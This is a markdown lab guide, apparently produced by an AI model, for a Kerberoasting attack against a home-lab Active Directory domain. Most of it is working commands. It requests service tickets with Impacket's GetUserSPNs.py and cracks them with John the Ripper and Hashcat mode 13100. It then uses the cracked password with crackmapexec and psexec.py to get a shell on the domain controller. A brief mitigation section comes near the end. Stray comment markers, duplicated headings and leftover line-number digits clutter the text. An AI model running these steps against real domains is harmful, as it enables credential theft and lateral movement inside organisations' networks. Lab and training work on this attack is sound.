<!-- <!-- 
---

### 5. `ATTACK_PROCEDURES.md`

```markdown
# 🚀 Kerberoasting Attack Procedures

This guide details the steps to perform a Kerberoasting attack from a Kali Linux attacker machine against the lab environment.

## Step 1: Verify Network Connectivity
Ensure your Kali Linux machine can resolve the domain and reach the Domain Controller.
```bash
ping xyz.com
ping 192.168.11.155 # Replace with your DC IP -->


# 🚀 Kerberoasting Attack Procedures

This guide details the step-by-step procedures to perform a Kerberoasting attack from a Kali Linux attacker machine against the lab Active Directory environment.

## 🎯 Objective
Extract and crack the Kerberos Ticket-Granting Service (TGS) ticket for a user account with a Service Principal Name (SPN) assigned, thereby revealing the plaintext password of the service account.

## 📋 Prerequisites
- **Attacker Machine**: Kali Linux with the `impacket` suite installed (`pip3 install impacket`).
- **Target Environment**: 
  - Domain Controller IP (e.g., `192.168.11.155`)
  - Domain Name (e.g., `xyz.com`)
  - A compromised domain user account with standard privileges (e.g., `Alice` with password `bubbles`).
  - At least one user account configured with an SPN (already set up via `refresh.ps1`).

---

## Step 1: Verify Network Connectivity
Ensure your Kali Linux machine can resolve the domain and reach the Domain Controller.
```bash
ping xyz.com
ping 192.168.11.155 # Replace with your actual DC IP




Step 2: Request Kerberoastable SPNs
Use Impacket's GetUserSPNs.py to query the Domain Controller for user accounts with an SPN and request their TGS tickets.
bash

1234
# Syntax:
# python3 GetUserSPNs.py <domain>/<username>:<password> -dc-ip <DC_IP> -request

python3 GetUserSPNs.py xyz.com/Alice:bubbles -dc-ip 192.168.11.155 -request


Note: The -request flag is crucial. It forces the Key Distribution Center (KDC) to return the encrypted TGS ticket, which contains the hash we need to crack.
Step 3: Save the Extracted Hash
The output will contain a block starting with $krb5tgs$23$*.... Copy this entire string and save it to a file named hash.txt.
bash

123456
# Create a directory for the attack artifacts
mkdir -p ~/kerberoasting_attack
cd ~/kerberoasting_attack

# Save the hash (replace the example hash with your actual terminal output)
echo '$krb5tgs$23$*HTTP_SERVICE$xyz.com$HTTP/HTTP_SERVICE.xyz.com$...[rest of the hash]...' > hash.txt




Step 4: Crack the Hash
Use a password cracking tool like John the Ripper or Hashcat to recover the plaintext password offline.
Option A: John the Ripper
bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

1
To view the cracked password after the run:
bash
john --show hash.txt

1
Option B: Hashcat
Kerberos 5 TGS-REP etype 23 (Kerberoasting) uses hash mode 13100.
bash
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --force

1
Step 5: Post-Exploitation
Once the password is cracked (e.g., iloveyou), you can use it to authenticate as the service account and pivot further into the network.
bash
# Example: Using CrackMapExec to verify the new credentials
crackmapexec smb 192.168.11.155 -u 'HTTP_SERVICE' -p 'iloveyou'

# Example: Using Impacket to get a shell or dump secrets
python3 psexec.py xyz.com/HTTP_SERVICE:'iloveyou'@192.168.11.155

12345
🛡️ Mitigation & Defense
Use Long, Complex Passwords: Service account passwords should be >25 characters, making them computationally infeasible to crack.
Use Group Managed Service Accounts (gMSA): gMSAs automatically manage and rotate complex, 120+ character passwords, rendering Kerberoasting ineffective.
Monitor for Anomalies: Alert on Event ID 4769 (A Kerberos service ticket was requested) with a high volume of requests from a single user, especially those requesting RC4 encryption (etype 23).
Enforce AES Encryption: Configure service accounts to require AES encryption for Kerberos, which significantly increases the computational cost of cracking attempts compared to RC4.

12345678

---

### How to Use This Project:
1. **On the Windows Management Machine/DC**: Save `schema.json`, `gen_ad.ps1`, and `refresh.ps1` in the same folder. Run `refresh.ps1` as Administrator to populate the domain with the vulnerable `HTTP_SERVICE` account.
2. **On Kali Linux**: Ensure `impacket` is installed. Follow the exact steps in `ATTACK_PROCEDURES.md` to query the DC, extract the `$krb5tgs$` hash, and crack it using `john` or `hashcat`.

Let me know if you need any adjustments to the IP addresses, domain names, or script logic to match your specific home lab setup! -->
